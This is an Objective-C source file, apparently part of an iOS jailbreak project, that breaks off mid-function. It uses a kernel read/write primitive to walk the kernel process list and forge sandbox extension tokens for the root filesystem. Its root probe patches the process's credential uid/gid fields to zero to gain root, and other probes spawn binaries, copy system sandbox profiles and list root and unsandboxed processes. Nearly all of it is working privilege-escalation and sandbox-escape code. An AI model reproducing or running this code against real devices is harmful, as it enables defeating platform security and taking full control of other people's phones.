#import "jb_probe.h"
#import "krw.h"
#import "sandbox_token.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"

#import <dirent.h>
#import <stdarg.h>
#import <errno.h>
#import <fcntl.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/sysctl.h>
#import <spawn.h>
#import <sys/wait.h>
#import <unistd.h>
#import <mach/mach_time.h>
#import <zlib.h>

extern char **environ;

extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

static NSMutableString *gLog;

static void PLog(NSString *format, ...) NS_FORMAT_FUNCTION(1, 2);
static void PLog(NSString *format, ...)
{
    va_list arguments;
    va_start(arguments, format);
    NSString *line = [[NSString alloc] initWithFormat:format
                                            arguments:arguments];
    va_end(arguments);
    NSLog(@"[JBPROBE] %@", line);
    if (!gLog) gLog = [NSMutableString string];
    [gLog appendFormat:@"%@\n", line];
}

static NSString *SysctlString(const char *name)
{
    char value[128] = {0};
    size_t size = sizeof value - 1;
    if (sysctlbyname(name, value, &size, NULL, 0) != 0) return nil;
    return @(value);
}

static NSString *BootIdentity(void)
{
    NSString *session = SysctlString("kern.bootsessionuuid");
    if (session.length) return session;
    struct timeval boot = {0};
    size_t size = sizeof boot;
    if (sysctlbyname("kern.boottime", &boot, &size, NULL, 0) != 0) return nil;
    return [NSString stringWithFormat:@"boot-%ld", (long)boot.tv_sec];
}

static NSString *DocumentsPath(NSString *name)
{
    NSString *home = NSHomeDirectory();
    NSString *documents = [home stringByAppendingPathComponent:@"Documents"];
    [NSFileManager.defaultManager createDirectoryAtPath:documents
                           withIntermediateDirectories:YES
                                            attributes:nil
                                                 error:nil];
    return [documents stringByAppendingPathComponent:name];
}

// Same pointer helpers the vendored Terminus sandbox walker uses.
static uint64_t Strip(uint64_t pointer)
{
    register uint64_t address __asm__("x0") = pointer;
    __asm__(".long 0xdac147e0" : "+r"(address)); // XPACD X0
    return address;
}

static BOOL IsKernelPointer(uint64_t pointer)
{
    uint64_t untagged = pointer | 0x0f00000000000000ULL;
    return untagged >= 0xfffffe0000000000ULL &&
        untagged < 0xfffffffffffff000ULL;
}

static BOOL KRead(uint64_t address, void *out, size_t size)
{
    if (!IsKernelPointer(address)) return NO;
    return krw_kreadbuf(address, out, size) == KRWStatusOK;
}

static BOOL KReadPtr(uint64_t address, uint64_t *out)
{
    uint64_t raw = 0;
    if (!KRead(address, &raw, sizeof raw)) return NO;
    *out = Strip(raw);
    return YES;
}

static int CountDirectory(NSString *path)
{
    DIR *directory = opendir(path.fileSystemRepresentation);
    if (!directory) return -errno;
    int entries = 0;
    while (readdir(directory)) ++entries;
    closedir(directory);
    return entries;
}

static NSString *SandboxWriteProbe(void)
{
    NSString *path = [NSString stringWithFormat:@"/private/var/mobile/.jbprobe_%d",
        getpid()];
    int fd = open(path.fileSystemRepresentation,
                  O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) {
        return [NSString stringWithFormat:@"write %@ denied errno=%d (%s)",
            path, errno, strerror(errno)];
    }
    ssize_t written = write(fd, "ok\n", 3);
    close(fd);
    unlink(path.fileSystemRepresentation);
    return [NSString stringWithFormat:@"write %@ %@", path,
        written == 3 ? @"OK" : @"short"];
}

static BOOL ConsumeTokens(NSDictionary<NSString *, NSString *> *tokens,
                          NSMutableDictionary<NSString *, NSNumber *> *handles)
{
    BOOL any = NO;
    for (NSString *path in tokens) {
        int64_t handle = sandbox_extension_consume(tokens[path].UTF8String);
        PLog(@"consume %@ -> handle %lld (%s)", path, handle,
             handle >= 0 ? "ok" : strerror(errno));
        if (handle >= 0) {
            any = YES;
            if (handles) handles[path] = @(handle);
        }
    }
    return any;
}

static void SaveStatus(NSString *line)
{
    [line writeToFile:DocumentsPath(@"jbprobe_status.txt") atomically:YES
             encoding:NSUTF8StringEncoding error:nil];
    NSData *data = [gLog dataUsingEncoding:NSUTF8StringEncoding];
    [data writeToFile:DocumentsPath(@"jbprobe.log") atomically:YES];
}

// Walks allproc (newest first) and returns the proc addresses of pid 1 and
// this process. Read-only. Also logs the proc_ro back-reference checks and
// the credential pointers found through the derived layout.
static void WalkProcessList(uint64_t slide, const KRWProcessLayout *layout,
                            uint64_t *selfProc, uint64_t *launchdProc)
{
    uint64_t head = 0;
    if (!KReadPtr(layout->allproc + slide, &head)) {
        PLog(@"allproc read failed at %#llx: %@", layout->allproc + slide,
             krw_last_error());
        return;
    }
    PLog(@"allproc head=%#llx (unslid %#llx + slide %#llx)", head,
         layout->allproc, slide);

    const int32_t self = getpid();
    uint64_t proc = head;
    uint64_t selfRO = 0, launchdRO = 0, selfCred = 0, launchdCred = 0;
    for (unsigned i = 0; proc && i < 4096; ++i) {
        int32_t pid = -1;
        if (!KRead(proc + layout->procPidOffset, &pid, sizeof pid)) {
            PLog(@"p_pid read failed at proc %#llx", proc);
            break;
        }
        if (pid == 1 || pid == self) {
            uint64_t ro = 0, backref = 0, cred = 0;
            BOOL ok = KReadPtr(proc + layout->procROOffset, &ro) &&
                KReadPtr(ro, &backref) &&
                KReadPtr(ro + layout->procROCredOffset, &cred);
            PLog(@"pid %d proc=%#llx ro=%#llx backref=%#llx cred=%#llx bytesok=%d",
                 pid, proc, ro, backref, cred, ok);
            if (ok) {
                uint64_t maskedBackref = backref | 0x0f00000000000000ULL;
                uint64_t maskedProc = proc | 0x0f00000000000000ULL;
                PLog(@"pid %d backref_match=%d", pid,
                     maskedBackref == maskedProc);
            }
            if (pid == 1) { *launchdProc = proc; launchdRO = ro; launchdCred = cred; }
            else { *selfProc = proc; selfRO = ro; selfCred = cred; }
        }
        if (*selfProc && *launchdProc) break;
        uint64_t next = 0;
        if (!KReadPtr(proc, &next)) {
            PLog(@"p_list next read failed at proc %#llx", proc);
            break;
        }
        proc = next;
    }
    PLog(@"walk done selfProc=%#llx launchdProc=%#llx selfRO=%#llx launchdRO=%#llx",
         *selfProc, *launchdProc, selfRO, launchdRO);
    PLog(@"cred pointers self=%#llx launchd=%#llx same=%d", selfCred,
         launchdCred, selfCred == launchdCred);
}


NSString *JBKernelcacheCachePath(void)
{
    NSString *machine = SysctlString("hw.machine");
    NSString *build = SysctlString("kern.osversion");
    NSURL *cachesURL = [[[NSFileManager defaultManager]
        URLsForDirectory:NSCachesDirectory inDomains:NSUserDomainMask]
        firstObject];
    NSString *directory = [[cachesURL
        URLByAppendingPathComponent:@"Kernelcaches" isDirectory:YES] path];
    [NSFileManager.defaultManager createDirectoryAtPath:directory
                           withIntermediateDirectories:YES
                                            attributes:nil error:nil];
    NSString *ident = [NSString stringWithFormat:@"%@-%@",
        machine.lowercaseString ?: @"", build ?: @""];
    return [directory stringByAppendingPathComponent:
        [NSString stringWithFormat:@"kernelcache.%@.im4p", ident]];
}

// The app ships the exact-build kernelcache gzip-compressed to keep the
// wireless install small. Expand it once into the KRW engine's cache slot.
static void EnsureKernelcache(void)
{
    NSString *dest = JBKernelcacheCachePath();
    NSDictionary *attrs = [NSFileManager.defaultManager
        attributesOfItemAtPath:dest error:nil];
    unsigned long long cachedSize = [(NSNumber *)attrs[NSFileSize]
        unsignedLongLongValue];
    if (cachedSize > 1024 * 1024) {
        PLog(@"kernelcache cache present: %@ (%llu bytes)", dest, cachedSize);
        return;
    }

    NSString *machine = SysctlString("hw.machine");
    NSString *build = SysctlString("kern.osversion");
    NSString *ident = [NSString stringWithFormat:@"%@-%@",
        machine.lowercaseString ?: @"", build ?: @""];
    NSString *source = [[NSBundle.mainBundle
        pathForResource:[NSString stringWithFormat:@"kernelcache.%@", ident]
                 ofType:@"gz"] copy];
    if (!source.length) {
        source = [NSBundle.mainBundle pathForResource:@"kernelcache"
                                                ofType:@"gz"];
    }
    if (!source.length) {
        PLog(@"no compressed kernelcache resource in bundle");
        return;
    }

    uint64_t start = mach_absolute_time();
    gzFile input = gzopen(source.fileSystemRepresentation, "rb");
    if (!input) {
        PLog(@"gzopen failed for %@ errno=%d", source, errno);
        return;
    }
    NSString *temporary = [dest stringByAppendingString:@".tmp"];
    FILE *output = fopen(temporary.fileSystemRepresentation, "wb");
    if (!output) {
        gzclose(input);
        PLog(@"fopen %@ failed errno=%d", temporary, errno);
        return;
    }
    uint8_t buffer[256 * 1024];
    uint64_t total = 0;
    int n = 0;
    while ((n = gzread(input, buffer, sizeof buffer)) > 0) {
        if (fwrite(buffer, 1, (size_t)n, output) != (size_t)n) break;
        total += (uint64_t)n;
    }
    int gzError = 0;
    const char *gzMessage = gzerror(input, &gzError);
    fclose(output);
    gzclose(input);
    if (gzError != Z_OK && gzError != Z_STREAM_END) {
        PLog(@"gzread error %d (%s) after %llu bytes", gzError,
             gzMessage ?: "?", total);
        unlink(temporary.fileSystemRepresentation);
        return;
    }
    rename(temporary.fileSystemRepresentation, dest.fileSystemRepresentation);

    mach_timebase_info_data_t timebase;
    mach_timebase_info(&timebase);
    uint64_t ms = (uint64_t)((__uint128_t)(mach_absolute_time() - start) *
        timebase.numer / timebase.denom / 1000000ULL);
    PLog(@"decompressed kernelcache %@ -> %@ (%llu bytes in %llu ms)",
         source.lastPathComponent, dest.lastPathComponent, total, ms);
}

static void RunProbe(void)
{
    @autoreleasepool {
        PLog(@"== JB PROBE START pid=%d uid=%d euid=%d", getpid(), getuid(),
             geteuid());
        PLog(@"machine=%@ build=%@", SysctlString("hw.machine"),
             SysctlString("kern.osversion"));

        // Baseline: the app sandbox should deny this before any token.
        PLog(@"before: /private/var/mobile/Library -> %d", CountDirectory(
            @"/private/var/mobile/Library"));
        PLog(@"before: %@", SandboxWriteProbe());

        int status = krw_init(^(NSString *line) {
            PLog(@"krw: %@", line);
        });
        if (status == KRWStatusSlideStaged) {
            PLog(@"krw_init staged the slide; retrying");
            status = krw_init(^(NSString *line) {
                PLog(@"krw: %@", line);
            });
        }
        if (status != KRWStatusOK) {
            PLog(@"krw_init failed (%d): %@", status, krw_last_error());
            SaveStatus(@"FAIL krw_init");
            return;
        }

        KRWInfo info = krw_info();
        PLog(@"krw ready slide=%#llx base=%#llx bulkWindow=%zu caps=%#llx",
             info.kernelSlide, info.kernelBase, info.bulkReadWindowSize,
             info.capabilities);

        KRWProcessLayout layout = {0};
        if (!krw_process_layout(&layout)) {
            PLog(@"krw_process_layout failed: %@", KRWProcessLayoutLastError());
        } else {
            PLog(@"layout allproc=%#llx procPid=%#x procRO=%#x procROCred=%#x "
                 @"credLabel=%#x labelSandbox=%#x",
                 layout.allproc, layout.procPidOffset, layout.procROOffset,
                 layout.procROCredOffset, layout.credLabelOffset,
                 layout.labelSandboxOffset);

            // The proc walk is expensive (one bulk-window reload per hop) and
            // sandbox_token repeats it; keep it behind a flag for now.
            if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-probe-walk"]) {
                uint64_t selfProc = 0, launchdProc = 0;
                WalkProcessList(info.kernelSlide, &layout, &selfProc, &launchdProc);
            }
        }

        NSString *failure = nil;
        NSDictionary<NSString *, NSString *> *tokens =
            krw_sandbox_issue_tokens(@[@"/", @"/private/var"],
                                     ^(NSString *line) { PLog(@"%@", line); },
                                     &failure);
        if (!tokens.count) {
            PLog(@"issue tokens failed: %@", failure ?: @"unknown");
            krw_deinit();
            SaveStatus(@"FAIL no tokens");
            return;
        }
        if (BootIdentity().length) {
            [@{@"boot": BootIdentity(), @"tokens": tokens}
                writeToFile:DocumentsPath(@".sbx_tokens.plist")
                atomically:YES];
            PLog(@"saved %lu tokens for boot %@", (unsigned long)tokens.count,
                 BootIdentity());
        }

        NSMutableDictionary<NSString *, NSNumber *> *handles =
            [NSMutableDictionary dictionary];
        BOOL consumed = ConsumeTokens(tokens, handles);
        PLog(@"tokens consumed=%d", consumed);

        PLog(@"after: /private/var/mobile/Library -> %d", CountDirectory(
            @"/private/var/mobile/Library"));
        PLog(@"after: / -> %d", CountDirectory(@"/"));
        PLog(@"after: %@", SandboxWriteProbe());
        struct stat st;
        int jb = lstat("/private/var/jb", &st);
        PLog(@"after: lstat /private/var/jb -> %d errno=%d", jb, errno);

        int closed = krw_deinit();
        PLog(@"krw_deinit=%d", closed);
        SaveStatus(consumed ? @"PASS sandbox escaped" : @"FAIL tokens not consumed");
    }
}


static void HexDump(const char *tag, const uint8_t *bytes, size_t size)
{
    NSMutableString *hex = [NSMutableString string];
    for (size_t i = 0; i < size; i += 16) {
        [hex appendFormat:@"\n%@ +%02zx: ", tag, i];
        for (size_t j = 0; j < 16 && i + j < size; ++j) {
            [hex appendFormat:@"%02x ", bytes[i + j]];
        }
    }
    PLog(@"%@", hex);
}

static void DumpDirectory(NSString *path, NSUInteger limit)
{
    NSArray<NSString *> *names = [[NSFileManager defaultManager]
        contentsOfDirectoryAtPath:path error:nil];
    if (!names) { PLog(@"dir %@: unavailable errno=%d", path, errno); return; }
    names = [names sortedArrayUsingSelector:@selector(compare:)];
    NSArray<NSString *> *shown = names.count > limit ?
        [names subarrayWithRange:NSMakeRange(0, limit)] : names;
    PLog(@"dir %@ (%lu): %@", path, (unsigned long)names.count,
         [shown componentsJoinedByString:@" "]);
}

static void RunRootProbe(void)
{
    @autoreleasepool {
        PLog(@"== JB ROOT PROBE START pid=%d uid=%d euid=%d", getpid(),
             getuid(), geteuid());
        PLog(@"machine=%@ build=%@", SysctlString("hw.machine"),
             SysctlString("kern.osversion"));

        // Reuse this boot's sandbox tokens if they were already issued.
        NSDictionary *cache = [NSDictionary dictionaryWithContentsOfFile:
            DocumentsPath(@".sbx_tokens.plist")];
        NSString *boot = BootIdentity();
        if ([cache[@"boot"] isEqual:boot] &&
            [cache[@"tokens"] isKindOfClass:NSDictionary.class]) {
            ConsumeTokens(cache[@"tokens"], nil);
        }
        PLog(@"tokens: Library=%d / =%d", CountDirectory(
            @"/private/var/mobile/Library"), CountDirectory(@"/"));

        int status = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
        if (status == KRWStatusSlideStaged) {
            status = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
        }
        if (status != KRWStatusOK) {
            PLog(@"krw_init failed (%d): %@", status, krw_last_error());
            SaveStatus(@"FAIL krw_init");
            return;
        }
        KRWInfo info = krw_info();
        KRWProcessLayout layout = {0};
        if (!krw_process_layout(&layout)) {
            PLog(@"krw_process_layout failed: %@", KRWProcessLayoutLastError());
            krw_deinit();
            SaveStatus(@"FAIL layout");
            return;
        }

        BOOL session = info.bulkReadWindowSize != 0 &&
            krw_kread_bulk_session_begin() == KRWStatusOK;
        PLog(@"bulk session=%d", session);

        uint64_t selfProc = 0, launchdProc = 0;
        uint64_t head = 0;
        if (!KReadPtr(layout.allproc + info.kernelSlide, &head)) {
            PLog(@"allproc read failed");
        }
        const int32_t selfPid = getpid();
        uint64_t proc = head;
        unsigned walked = 0;
        for (; proc && walked < 4096; ++walked) {
            int32_t pid = -1;
            uint64_t next = 0;
            if (!KReadPtr(proc, &next)) {
                PLog(@"next read failed at %#llx after %u", proc, walked);
                break;
            }
            if (!KRead(proc + layout.procPidOffset, &pid, sizeof pid)) {
                PLog(@"pid read failed at %#llx after %u", proc, walked);
                break;
            }
            if (pid == 1) launchdProc = proc;
            if (pid == selfPid) selfProc = proc;
            if (selfProc && launchdProc) break;
            if (walked && walked % 32 == 0) {
                PLog(@"walk %u: proc=%#llx pid=%d", walked, proc, pid);
            }
            proc = next;
        }
        PLog(@"walk done after %u: self=%#llx launchd=%#llx", walked, selfProc,
             launchdProc);

        if (selfProc && launchdProc) {
            uint64_t selfRO = 0, selfCred = 0, launchdRO = 0, launchdCred = 0;
            KReadPtr(selfProc + layout.procROOffset, &selfRO);
            KReadPtr(selfRO + layout.procROCredOffset, &selfCred);
            KReadPtr(launchdProc + layout.procROOffset, &launchdRO);
            KReadPtr(launchdRO + layout.procROCredOffset, &launchdCred);
            PLog(@"self ro=%#llx cred=%#llx launchd ro=%#llx cred=%#llx",
                 selfRO, selfCred, launchdRO, launchdCred);

            uint8_t selfBytes[0x90] = {0}, launchdBytes[0x90] = {0};
            if (selfCred && KRead(selfCred, selfBytes, sizeof selfBytes)) {
                HexDump(@"self", selfBytes, 0x80);
            }
            if (launchdCred && KRead(launchdCred, launchdBytes, sizeof launchdBytes)) {
                HexDump(@"launchd", launchdBytes, 0x80);
            }

            // Patch this process's credential fields in place: uid/ruid at
            // cred+0x18, svuid/ngroups at +0x20, rgid/svgid at +0x68.
            uint64_t orig18 = 0, orig20 = 0, orig68 = 0;
            KRead(selfCred + 0x18, &orig18, 8);
            KRead(selfCred + 0x20, &orig20, 8);
            KRead(selfCred + 0x68, &orig68, 8);
            PLog(@"cred orig 0x18=%#llx 0x20=%#llx 0x68=%#llx", orig18, orig20, orig68);
            int r1 = krw_kwrite64_exact(selfCred + 0x18, 0);
            PLog(@"write uid/ruid -> %d uid=%d euid=%d", r1, getuid(), geteuid());
            int r2 = krw_kwrite64_exact(selfCred + 0x20, 0);
            PLog(@"write svuid/ngroups -> %d uid=%d gid=%d", r2, getuid(), getgid());
            int r3 = krw_kwrite64_exact(selfCred + 0x68, 0);
            PLog(@"write rgid/svgid -> %d uid=%d euid=%d gid=%d egid=%d", r3,
                 getuid(), geteuid(), getgid(), getegid());

            // What does the filesystem look like, and what can we exec?
            DumpDirectory(@"/", 24);
            DumpDirectory(@"/bin", 24);
            DumpDirectory(@"/usr/bin", 24);
            DumpDirectory(@"/sbin", 24);
            DumpDirectory(@"/private/var", 24);
            for (NSString *candidate in @[@"/bin/launchctl", @"/sbin/launchd",
                                          @"/bin/sh", @"/bin/ls", @"/usr/bin/id",
                                          @"/usr/bin/killall", @"/usr/bin/true"]) {
                struct stat st;
                PLog(@"stat %@ -> %d errno=%d", candidate,
                     stat(candidate.fileSystemRepresentation, &st), errno);
            }
            int dac = open("/private/var/.jbprobe_root", O_WRONLY | O_CREAT | O_TRUNC, 0644);
            PLog(@"root-level write /private/var: fd=%d errno=%d", dac, errno);
            if (dac >= 0) { close(dac); unlink("/private/var/.jbprobe_root"); }

            // Restore the credential fields so the process exits cleanly.
            krw_kwrite64_exact(selfCred + 0x18, orig18);
            krw_kwrite64_exact(selfCred + 0x20, orig20);
            krw_kwrite64_exact(selfCred + 0x68, orig68);
            PLog(@"restored: uid=%d euid=%d", getuid(), geteuid());
        }

        if (session) krw_kread_bulk_session_end();
        PLog(@"krw_deinit=%d", krw_deinit());
        SaveStatus(@"DONE root probe");
    }
}


static BOOL SandboxAccessible(void)
{
    return CountDirectory(@"/private/var/mobile/Library") >= 0;
}

static unsigned gSpawnIndex;

static void TrySpawn(NSString *path)
{
    struct stat st;
    if (stat(path.fileSystemRepresentation, &st) != 0) {
        PLog(@"spawn %@: stat failed errno=%d (%s)", path, errno,
             strerror(errno));
        return;
    }
    unsigned index = ++gSpawnIndex;
    NSString *outPath = [NSString stringWithFormat:
        @"/private/var/mobile/.jbexec_out_%u", index];
    unlink(outPath.fileSystemRepresentation);

    pid_t pid = 0;
    char *arguments[] = {(char *)path.lastPathComponent.UTF8String, NULL};
    posix_spawn_file_actions_t actions;
    posix_spawn_file_actions_init(&actions);
    posix_spawn_file_actions_addopen(&actions, STDOUT_FILENO,
        outPath.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    posix_spawn_file_actions_addopen(&actions, STDERR_FILENO,
        outPath.fileSystemRepresentation, O_WRONLY | O_CREAT | O_APPEND, 0644);
    int rc = posix_spawn(&pid, path.fileSystemRepresentation, &actions, NULL,
                         arguments, environ);
    posix_spawn_file_actions_destroy(&actions);
    if (rc != 0) {
        PLog(@"spawn[%u] %@ -> rc=%d (%s) mode=%#o", index,
             path.lastPathComponent, rc, strerror(rc), st.st_mode & 0777);
        return;
    }
    int status = 0;
    pid_t waited = waitpid(pid, &status, 0);
    BOOL exited = WIFEXITED(status);
    BOOL signaled = WIFSIGNALED(status);
    NSString *output = [NSString stringWithContentsOfFile:outPath
                                                 encoding:NSUTF8StringEncoding
                                                    error:nil];
    output = [output stringByTrimmingCharactersInSet:
        NSCharacterSet.whitespaceAndNewlineCharacterSet];
    PLog(@"spawn[%u] %@ -> pid=%d waited=%d exited=%d code=%d signaled=%d "
         @"sig=%d mode=%#o out=%@", index, path.lastPathComponent, pid, waited,
         exited, exited ? WEXITSTATUS(status) : -1, signaled,
         signaled ? WTERMSIG(status) : 0, st.st_mode & 0777,
         output.length > 160 ? [output substringToIndex:160] : (output ?: @""));
}

static void EnsureSandboxTokens(void)
{
    NSDictionary *cache = [NSDictionary dictionaryWithContentsOfFile:
        DocumentsPath(@".sbx_tokens.plist")];
    NSString *boot = BootIdentity();
    if ([cache[@"boot"] isEqual:boot] &&
        [cache[@"tokens"] isKindOfClass:NSDictionary.class]) {
        ConsumeTokens(cache[@"tokens"], nil);
    }
    if (SandboxAccessible()) {
        PLog(@"existing tokens work for this boot");
        return;
    }

    int status = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
    if (status == KRWStatusSlideStaged) {
        status = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
    }
    if (status != KRWStatusOK) {
        PLog(@"krw_init failed (%d): %@", status, krw_last_error());
        return;
    }
    KRWProcessLayout layout = {0};
    if (!krw_process_layout(&layout)) {
        PLog(@"layout failed: %@", KRWProcessLayoutLastError());
        krw_deinit();
        return;
    }
    NSString *failure = nil;
    NSDictionary<NSString *, NSString *> *tokens =
        krw_sandbox_issue_tokens(@[@"/", @"/private/var"],
                                 ^(NSString *line) { PLog(@"%@", line); },
                                 &failure);
    if (tokens.count) {
        [@{@"boot": boot ?: @"", @"tokens": tokens}
            writeToFile:DocumentsPath(@".sbx_tokens.plist") atomically:YES];
        ConsumeTokens(tokens, nil);
    } else {
        PLog(@"issue tokens failed: %@", failure ?: @"unknown");
    }
    // Keep KRW alive when initialized here; EnsureKRW() that follows in
    // RunRemoteProbe is idempotent (krw_init returns early when ready=YES).
    // Calling krw_deinit() here broke the subsequent worker connect on the
    // first run of each boot.
}

static KRWProcessLayout gExecLayout;
static BOOL gExecLayoutReady;

static BOOL EnsureKRW(void)
{
    int status = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
    if (status == KRWStatusSlideStaged) {
        status = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
    }
    if (status != KRWStatusOK) {
        PLog(@"krw_init failed (%d): %@", status, krw_last_error());
        return NO;
    }
    if (!krw_process_layout(&gExecLayout)) {
        PLog(@"krw_process_layout failed: %@", KRWProcessLayoutLastError());
        krw_deinit();
        return NO;
    }
    gExecLayoutReady = YES;
    return YES;
}

static void RunExecProbe(void)
{
    @autoreleasepool {
        PLog(@"== JB EXEC PROBE START pid=%d uid=%d", getpid(), getuid());
        EnsureSandboxTokens();
        PLog(@"tokens: Library=%d / =%d", CountDirectory(
            @"/private/var/mobile/Library"), CountDirectory(@"/"));

        DumpDirectory(@"/", 40);
        DumpDirectory(@"/bin", 40);
        DumpDirectory(@"/sbin", 40);
        DumpDirectory(@"/usr/bin", 40);
        DumpDirectory(@"/usr/libexec", 40);

        // Apple platform binaries (if present): tests sandbox exec policy.
        for (NSString *candidate in @[@"/bin/ps", @"/bin/df",
                                      @"/sbin/ifconfig", @"/sbin/mount_tmpfs",
                                      @"/usr/bin/meminfo", @"/usr/bin/ltop",
                                      @"/usr/bin/fileproviderctl",
                                      @"/usr/bin/brctl"]) {
            struct stat st;
            if (stat(candidate.fileSystemRepresentation, &st) == 0) {
                TrySpawn(candidate);
            } else {
                PLog(@"absent %@", candidate);
            }
        }

        // Bundled helpers signed with our developer identity / ad-hoc / raw.
        NSString *bundle = NSBundle.mainBundle.bundlePath;
        for (NSString *name in @[@"jbtool-dev", @"jbtool-adhoc", @"jbtool-raw"]) {
            NSString *path = [bundle stringByAppendingPathComponent:name];
            PLog(@"helper %@ exists=%d", name,
                 [NSFileManager.defaultManager fileExistsAtPath:path]);
            TrySpawn(path);
        }

        // Ad-hoc copy written into the app's Documents at runtime.
        NSString *docs = DocumentsPath(@"jbtool-runtime");
        NSData *data = [NSData dataWithContentsOfFile:
            [bundle stringByAppendingPathComponent:@"jbtool-adhoc"]];
        if (data) {
            [data writeToFile:docs atomically:YES];
            chmod(docs.fileSystemRepresentation, 0755);
            TrySpawn(docs);
        }

        // Grab the system sandbox profiles for offline analysis.
        DumpDirectory(@"/System/Library/Sandbox/Profiles", 60);
        for (NSString *profile in @[@"application.sb", @"platform.sb",
                                    @"container.sb", @"sandboxd.sb"]) {
            NSString *path = [@"/System/Library/Sandbox/Profiles"
                stringByAppendingPathComponent:profile];
            NSData *profileData = [NSData dataWithContentsOfFile:path];
            if (profileData.length) {
                [profileData writeToFile:DocumentsPath(profile) atomically:YES];
                PLog(@"profile %@ copied (%lu bytes)", profile,
                     (unsigned long)profileData.length);
            } else {
                PLog(@"profile %@ unavailable errno=%d", profile, errno);
            }
        }

        // Try issuing executable extension tokens while the widened own
        // extension is open, then retry the spawns.
        if (EnsureKRW()) {
            NSString *hi = NSBundle.mainBundle.bundlePath;
            NSArray<NSString *> *classes = @[@"com.apple.sandbox.executable",
                                             @"com.apple.app-sandbox.read-write"];
            NSArray<NSString *> *paths = @[
                [hi stringByAppendingPathComponent:@"jbtool-dev"],
                [hi stringByAppendingPathComponent:@"jbtool-adhoc"],
                [hi stringByAppendingPathComponent:@"jbtool-raw"],
                @"/bin/ps", @"/usr/bin/meminfo", @"/", @"/private/var"];
            NSString *failure = nil;
            NSDictionary<NSString *, NSString *> *issued =
                krw_sandbox_issue_tokens_classes(classes, paths,
                    ^(NSString *line) { PLog(@"%@", line); }, &failure);
            PLog(@"class tokens issued=%lu failure=%@",
                 (unsigned long)issued.count, failure ?: @"none");
            NSArray<NSString *> *keys = [issued.allKeys
                sortedArrayUsingSelector:@selector(compare:)];
            for (NSString *key in keys) {
                int64_t handle = sandbox_extension_consume(
                    issued[key].UTF8String);
                PLog(@"consume[%@] -> %lld (%s)", key, handle,
                     handle >= 0 ? "ok" : strerror(errno));
            }
            krw_deinit();
            PLog(@"-- retry spawns after executable tokens --");
            TrySpawn([hi stringByAppendingPathComponent:@"jbtool-dev"]);
            TrySpawn([hi stringByAppendingPathComponent:@"jbtool-adhoc"]);
            TrySpawn([hi stringByAppendingPathComponent:@"jbtool-raw"]);
            TrySpawn(@"/bin/ps");
            TrySpawn(@"/usr/bin/meminfo");
        }

        for (NSString *tag in @[@"tool"]) {
            NSString *path = [NSString stringWithFormat:@"/private/var/mobile/.jbtool_%@", tag];
            PLog(@"marker %@ exists=%d", tag,
                 [[NSFileManager defaultManager] fileExistsAtPath:path]);
        }
        PLog(@"exec probe done");
        SaveStatus(@"DONE exec probe");
    }
}


static void RunCensusProbe(void)
{
    @autoreleasepool {
        PLog(@"== JB CENSUS START pid=%d uid=%d", getpid(), getuid());
        if (!EnsureKRW()) {
            SaveStatus(@"FAIL census krw");
            return;
        }
        KRWInfo info = krw_info();
        BOOL session = info.bulkReadWindowSize != 0 &&
            krw_kread_bulk_session_begin() == KRWStatusOK;
        uint64_t head = 0;
        if (!KReadPtr(gExecLayout.allproc + info.kernelSlide, &head)) {
            PLog(@"allproc read failed");
            return;
        }

        // Discover p_comm offset from our own proc image.
        const char *wantName = NSProcessInfo.processInfo.processName.UTF8String;
        uint64_t selfProc = 0, proc = head;
        unsigned walked = 0;
        for (; proc && walked < 4096; ++walked) {
            int32_t pid = -1;
            uint64_t next = 0;
            if (!KReadPtr(proc, &next) ||
                !KRead(proc + gExecLayout.procPidOffset, &pid, 4)) break;
            if (pid == getpid()) { selfProc = proc; break; }
            proc = next;
        }
        uint32_t commOffset = 0;
        if (selfProc) {
            uint8_t buf[0x500];
            if (KRead(selfProc + 0x300, buf, sizeof buf)) {
                size_t wantLen = strlen(wantName);
                for (size_t i = 0; i + wantLen < sizeof buf; ++i) {
                    if (!memcmp(buf + i, wantName, wantLen) &&
                        buf[i + wantLen] == 0) {
                        commOffset = 0x300 + (uint32_t)i;
                        break;
                    }
                }
            }
        }
        PLog(@"self=%#llx commOffset=%#x (%s)", selfProc, commOffset, wantName);

        NSArray<NSString *> *states = @[@"SIDL", @"ZOMB", @"RUN", @"SSTOP"];
        NSMutableString *out = [NSMutableString string];
        unsigned count = 0, rootCount = 0, noSandboxCount = 0;
        unsigned rootNoSandbox = 0;
        proc = head;
        while (proc && count < 4096) {
            uint64_t next = 0, ro = 0, cred = 0, label = 0, sandbox = 0;
            int32_t pid = -1, uid = -1, state = -1;
            char comm[17] = {0};
            if (!KReadPtr(proc, &next)) break;
            KRead(proc + gExecLayout.procPidOffset, &pid, 4);
            if (commOffset) KRead(proc + commOffset, comm, 16);
            if (KReadPtr(proc + gExecLayout.procROOffset, &ro)) {
                if (KReadPtr(ro + gExecLayout.procROCredOffset, &cred)) {
                    KRead(cred + 0x18, &uid, 4);
                    if (KReadPtr(cred + gExecLayout.credLabelOffset, &label)) {
                        KReadPtr(label + gExecLayout.labelSandboxOffset,
                                 &sandbox);
                    }
                }
            }
            for (int i = 0; i < 16; ++i) {
                if (comm[i] && (comm[i] < 0x20 || comm[i] > 0x7e)) {
                    comm[i] = '?';
                }
            }
            [out appendFormat:@"pid=%d ppid? uid=%d sandbox=%#llx %.16s\n",
                pid, uid, sandbox, comm];
            if (uid == 0) {
                ++rootCount;
                if (sandbox == 0) ++rootNoSandbox;
            }
            if (sandbox == 0) ++noSandboxCount;
            ++count;
            if (count % 128 == 0) PLog(@"census %u...", count);
            proc = next;
        }
        [out writeToFile:DocumentsPath(@"census.txt") atomically:YES
                 encoding:NSUTF8StringEncoding error:nil];
        PLog(@"census done: %u procs, uid0=%u, noSandbox=%u, uid0+noSandbox=%u",
             count, rootCount, noSandboxCount, rootNoSandbox);
        if (session) krw_kread_bulk_session_end();
        PLog(@"krw_deinit=%d", krw_deinit());
        SaveStatus(@"DONE census");
    }
}


static void CheckRootOpsResult(void)
{
